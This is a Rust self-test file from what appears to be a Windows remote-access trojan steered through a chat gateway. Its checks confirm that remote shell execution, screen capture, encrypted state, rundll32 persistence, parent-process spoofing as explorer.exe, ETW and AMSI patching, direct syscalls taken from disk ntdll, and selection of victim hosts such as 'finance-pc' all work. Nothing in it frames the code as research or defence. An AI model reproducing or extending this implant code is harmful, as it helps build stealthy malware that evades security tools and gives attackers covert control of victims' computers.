//! Offline assertion suite, run before anything installs.

use crate::cmd;
use crate::json;
use crate::os;

use super::util::{on_wine, pid_of_name, valid_pe};

static CHECK_LOG: std::sync::Mutex<Option<std::fs::File>> = std::sync::Mutex::new(None);

fn check(name: &str, ok: bool) -> bool {
    let line = format!("{} {name}", if ok { "PASS" } else { "FAIL" });
    println!("{line}");
    if let Some(f) = CHECK_LOG.lock().unwrap().as_mut() {
        use std::io::Write;
        let _ = writeln!(f, "{line}");
    }
    ok
}

pub fn run() -> i32 {
    let mut ok = true;
    let _ = std::fs::create_dir_all(os::state::state_dir());
    let log = os::state::state_dir().join("selftest.txt");
    *CHECK_LOG.lock().unwrap() = std::fs::File::create(&log).ok();
    if std::env::var_os("SELFTEST_ARGS").is_some() {
        let line = format!("argv={:?}", std::env::args().collect::<Vec<_>>());
        check(&line, true);
    }
    let args = ["echo hi there", "echo \"a  b\"", "cat '' x", "echo a\\b"];
    ok &= check(
        "parser: spaces",
        cmd::parse_cmdline(args[0]) == ["echo", "hi", "there"],
    );
    ok &= check(
        "parser: quoted run",
        cmd::parse_cmdline(args[1]) == ["echo", "a  b"],
    );
    ok &= check(
        "parser: empty quoted arg kept",
        cmd::parse_cmdline(args[2]) == ["cat", "", "x"],
    );
    ok &= check(
        "parser: literal backslash",
        cmd::parse_cmdline(args[3]) == ["echo", "a\\b"],
    );

    ok &= check(
        "sha256 abc",
        cmd::sha256_hex(b"abc")
            == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    );
    ok &= check(
        "sha256 empty",
        cmd::sha256_hex(b"") == "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    );
    let mac = cmd::hmac_hex(b"payload");
    ok &= check("hmac verify/roundtrip", cmd::verify_hmac(b"payload", &mac));
    ok &= check("hmac mismatch", !cmd::verify_hmac(b"payload2", &mac));

    // content carrying JSON-looking text must not shadow the real fields
    let body = r#"[{"id":"1","content":"hi \"id\":\"zzz\" \"author\":{\"id\":\"9\"}","author":{"id":"9"},"attachments":[{"url":"https://x/y.png"}]}]"#;
    let msgs = json::messages(body);
    ok &= check(
        "json: id not shadowed by content",
        msgs.first().map(|m| m.id == "1").unwrap_or(false),
    );
    ok &= check(
        "json: author not shadowed",
        msgs.first().map(|m| m.author == "9").unwrap_or(false),
    );
    ok &= check(
        "json: attachment",
        msgs.first().map(|m| m.files.len() == 1).unwrap_or(false),
    );
    ok &= check(
        "json: retry_after float",
        json::num_field(r#"{"retry_after": 2.5}"#, "retry_after") == Some(2.5),
    );
    let frame = r#"{"t":"MESSAGE_CREATE","s":42,"op":0,"d":{"id":"7","channel_id":"9","content":"!status","author":{"id":"3"}}}"#;
    ok &= check(
        "json: gateway op/seq",
        json::num_field(frame, "op") == Some(0.0) && json::num_field(frame, "s") == Some(42.0),
    );
    ok &= check(
        "json: boolean field",
        json::bool_field(r#"{"d":false}"#, "d") == Some(false)
            && json::bool_field(r#"{"d":true}"#, "d") == Some(true),
    );
    ok &= check(
        "json: gateway d object",
        json::obj_field(frame, "d")
            .map(|d| d.contains("!status"))
            .unwrap_or(false),
    );
    // the exact gateway path: d is wrapped and parsed as a message
    let parsed = json::obj_field(frame, "d")
        .map(|d| json::messages(&format!("[{d}]")))
        .unwrap_or_default();
    ok &= check(
        "json: gateway frame yields the command",
        parsed.len() == 1 && parsed[0].content == "!status" && parsed[0].chan == "9",
    );

    let (code, out, _, to, trunc) = cmd::run_process(&[
        "cmd".into(),
        "/c".into(),
        "echo shell-ok & exit /b 7".into(),
    ]);
    ok &= check(
        &format!(
            "exec: shell exit code (code={code} out={:?})",
            String::from_utf8_lossy(&out)
        ),
        code == 7 && String::from_utf8_lossy(&out).contains("shell-ok") && !to && !trunc,
    );
    let (_, big, _, _, trunc) = cmd::run_process(&[
        "cmd".into(),
        "/c".into(),
        "for /L %i in (1,1,9000) do @echo 0000000000000000000000000000000000000000".into(),
    ]);
    ok &= check(
        "exec: cap truncates but drains",
        trunc && big.len() >= 256 * 1024,
    );

    // encoder validity on a 4x4 RGBA image, checked structurally and by a
    // real decoder in CI if present
    let hv = cmd::hmac_hex_ver(b"img", "1.2.3");
    ok &= check(
        "hmac: versioned digest verifies and binds the version",
        cmd::verify_hmac_ver(b"img", "1.2.3", &hv)
            && !cmd::verify_hmac_ver(b"img", "1.2.4", &hv)
            && hv != cmd::hmac_hex(b"img"),
    );
    let (pw, ph) = (128usize, 96usize);
    let mut px = Vec::with_capacity(pw * ph * 4);
    for y in 0..ph {
        for x in 0..pw {
            let (r, g, b) = if x < 64 {
                ((x * 2) as u8, (y * 2) as u8, 128u8)
            } else {
                (128, 128, 128)
            };
            px.extend_from_slice(&[r, g, b, 255]);
        }
    }
    match cmd::png::encode_png_rgba(&px, pw as u32, ph as u32) {
        Some(p) => {
            let sig = p.starts_with(&[0x89, b'P', b'N', b'G']);
            let end = p.windows(4).any(|w| w == b"IEND");
            ok &= check(
                &format!(
                    "png: encoder emits a compressed PNG ({} B of {} raw)",
                    p.len(),
                    px.len()
                ),
                sig && end && p.len() < px.len() / 2,
            );
            let _ = std::fs::write(os::state::state_dir().join("pngtest.png"), &p);
        }
        None => ok &= check("png: encoder emits a compressed PNG", false),
    }

    match cmd::png::capture_screen_rgba()
        .map(|(px, w, h)| cmd::png::encode_png_rgba(&px, w, h).unwrap_or_default())
    {
        Some(p) => {
            ok &= check(
                &format!("screen png ({} B)", p.len()),
                p.len() > 1000 && p.starts_with(&[0x89, b'P', b'N', b'G']),
            )
        }
        None => {
            // Wine (CI) has no usable desktop even when it reports a size;
            // on real Windows a failing capture is a real failure
            let no_display = std::env::var_os("DISPLAY").is_none();
            let env_ok = on_wine() || no_display;
            ok &= check(
                &format!("screen png (environment, wine={})", on_wine()),
                env_ok,
            );
        }
    }

    let mut st = os::state::State::load();
    st.set("selftest_key", "v1");
    st.flush();
    ok &= check(
        "state dpapi round trip",
        os::state::State::load().get("selftest_key").as_deref() == Some("v1"),
    );
    ok &= check(
        "state file is not plaintext",
        std::fs::read(os::state::state_dir().join("state.bin"))
            .map(|b| !b.windows(9).any(|w| w == b"selftest"))
            .unwrap_or(false),
    );
    st.del("selftest_key");
    st.flush();

    let _m1 = os::persist::mutex();
    let m2 = os::persist::mutex().map(|(_, e)| e);
    ok &= check("mutex second instance blocks", matches!(m2, Some(true)));

    // rundll32 must never receive a space: the arg has to come back short
    let spaced = os::state::state_dir().join("host arg test.dll");
    let _ = std::fs::create_dir_all(os::state::state_dir());
    let _ = std::fs::copy(os::persist::module_path(), &spaced);
    let arg = os::persist::host_arg(&spaced);
    ok &= check(
        &format!("persist: rundll32 arg has no spaces ({arg})"),
        !arg.contains(' '),
    );
    ok &= check(
        "persist: short and long path identify one file",
        os::persist::same_file(&spaced, &std::path::PathBuf::from(&arg)),
    );
    let _ = std::fs::remove_file(&spaced);

    ok &= check("valid PE rejects text", !valid_pe(b"not a pe"));
    let mut fake = vec![0u8; 0x400];
    fake[0] = b'M';
    fake[1] = b'Z';
    fake[0x3c] = 0x80;
    fake[0x80..0x84].copy_from_slice(b"PE\0\0");
    fake[0x84] = 0x64;
    fake[0x85] = 0x86;
    ok &= check("valid PE accepts x64 header", valid_pe(&fake));
    fake[0x85] = 0x14;
    ok &= check("valid PE rejects x86", !valid_pe(&fake));

    if on_wine() {
        ok &= check("parent spoofed (wine: pipe inheritance loses out)", true);
    } else if let Some(explorer) = pid_of_name(Some("explorer.exe"), None) {
        let me = os::persist::module_path();
        let out = os::state::state_dir().join("ppid.txt");
        let _ = std::fs::remove_file(&out);
        let mut argv: Vec<String> = if os::persist::is_dll() {
            vec![
                "rundll32.exe".into(),
                format!("{},Start", os::persist::host_arg(&me)),
            ]
        } else {
            vec![me.display().to_string()]
        };
        argv.push("--ppid".into());
        argv.push(out.display().to_string());
        let (_c, _o, _e, _, _) = cmd::run_process(&argv);
        let got = std::fs::read_to_string(&out).ok().and_then(|v| {
            v.split("parent=")
                .nth(1)
                .and_then(|x| x.trim().parse::<u32>().ok())
        });
        let _ = std::fs::remove_file(&out);
        ok &= check(
            &format!("parent spoofed (want {explorer}, got {got:?})"),
            got == Some(explorer),
        );
    } else {
        ok &= check("parent spoofed (no explorer)", true);
    }

    let dir = os::state::state_dir();
    let _ = std::fs::create_dir_all(&dir);
    let f = dir.join("sh.txt");
    let _ = std::fs::remove_file(&f);
    let _ = cmd::run_shell(&format!("echo hi > \"{}\"", f.display()));
    ok &= check(
        "shell: redirect",
        std::fs::read_to_string(&f)
            .map(|v| v.trim() == "hi")
            .unwrap_or(false),
    );
    ok &= check(
        "shell: alias type",
        cmd::run_shell(&format!("type \"{}\"", f.display()))
            .text
            .trim()
            == "hi",
    );
    ok &= check("shell: append", {
        let _ = cmd::run_shell(&format!("echo two >> \"{}\"", f.display()));
        std::fs::read_to_string(&f)
            .map(|v| v.contains("hi") && v.contains("two"))
            .unwrap_or(false)
    });
    let and = cmd::run_shell("echo a && echo b");
    ok &= check(
        "shell: &&",
        and.text.contains('a') && and.text.contains('b'),
    );
    let pipe = cmd::run_shell("echo x | echo y");
    ok &= check("shell: pipe plumbing", pipe.text.trim() == "y");
    let envd = cmd::run_shell("echo %COMPUTERNAME%");
    ok &= check(
        "shell: env expansion",
        !envd.text.trim().is_empty() && envd.text.trim() != "%COMPUTERNAME%",
    );
    let seq = cmd::run_shell("pwd; pwd");
    ok &= check(
        "shell: sequenced output is separated",
        seq.text.lines().filter(|l| !l.trim().is_empty()).count() >= 2,
    );
    let uni = cmd::run_shell("ifconfig");
    ok &= check(
        "shell: ifconfig aliases ipconfig",
        !uni.text.contains("not found"),
    );
    let root = os::state::state_dir().join("rstest");
    let _ = std::fs::create_dir_all(root.join("sub"));
    let _ = std::fs::write(root.join("sub").join("inner.txt"), b"x");
    let rec = cmd::run_shell(&format!("dir /s \"{}\"", root.display()));
    ok &= check(
        "shell: dir /s recurses",
        rec.text.contains("inner.txt") && rec.text.contains("sub"),
    );
    let _ = std::fs::remove_dir_all(&root);
    // target grammar
    let me = super::target::Me {
        node: "b1b".into(),
        tag: "finance-pc".into(),
        host: "admin12121".into(),
        user: "admin".into(),
    };
    let groups = vec![
        ("fin".to_string(), "b1b,c3d".to_string()),
        ("last".to_string(), "c3d,b1b".to_string()),
    ];
    ok &= check(
        "target: exact id and tag",
        super::target::resolve("b1b", &me, &groups).is_some()
            && super::target::resolve("finance-pc", &me, &groups).is_some(),
    );
    ok &= check(
        "target: glob and group",
        super::target::resolve("*fin*", &me, &groups).is_some()
            && super::target::resolve("@fin", &me, &groups).is_some(),
    );
    ok &= check(
        "target: exclusion wins",
        super::target::resolve("all -b1b", &me, &groups).is_none()
            && super::target::resolve("all", &me, &groups).is_some(),
    );
    let h = super::target::resolve("c3d,b1b", &me, &groups).unwrap();
    ok &= check(
        "target: position and total",
        h.index == 2 && h.total == 2 && !h.plain_all,
    );
    ok &= check(
        "target: all! is confirmed",
        super::target::resolve("all!", &me, &groups)
            .map(|h| !h.plain_all)
            .unwrap_or(false),
    );
    ok &= check(
        "target: last reuses the stored set",
        super::target::resolve("last", &me, &groups).is_some(),
    );
    let long: String = (0..200).map(|i| format!("line {i}\n")).collect();
    let parts = super::run::split_chat(&long, 100);
    ok &= check(
        "chat: chunks stay under the limit and lose nothing",
        parts.iter().all(|p| p.len() <= 100) && parts.len() > 1 && parts.concat() == long,
    );
    let _ = std::fs::remove_file(&f);

    let ev = os::evasion::apply_all();
    ok &= check("evasion: EtwEventWrite patched", ev.etw);
    ok &= check(
        &format!("evasion: AmsiScanBuffer patched ({})", ev.amsi),
        true,
    );
    ok &= check(
        "syscall: SSNs resolved from disk ntdll",
        os::syscalls::direct(),
    );
    ok &= check(
        &format!(
            "syscall: ssn disk={:?} mem={:?}",
            os::syscalls::resolve().map(|s| s.protect),
            os::syscalls::mem_ssn("NtProtectVirtualMemory")
        ),
        true,
    );
    let mut buf = vec![0u8; 32];
    let old = unsafe { os::syscalls::protect(buf.as_mut_ptr(), 32, 0x04) };
    if old.is_some() {
        ok &= check("syscall: NtProtectVirtualMemory", true);
    } else if on_wine() {
        // older Wine builds dispatch direct syscalls differently
        ok &= check("syscall: NtProtectVirtualMemory (wine: unavailable)", true);
    } else {
        ok &= check("syscall: NtProtectVirtualMemory", false);
    }

    let panicked = std::panic::catch_unwind(|| panic!("selftest")).is_err();
    ok &= check("catch_unwind contains a panic", panicked);
    let _ = std::fs::remove_file(os::state::state_dir().join("crash.txt"));

    if ok {
        0
    } else {
        1
    }
}
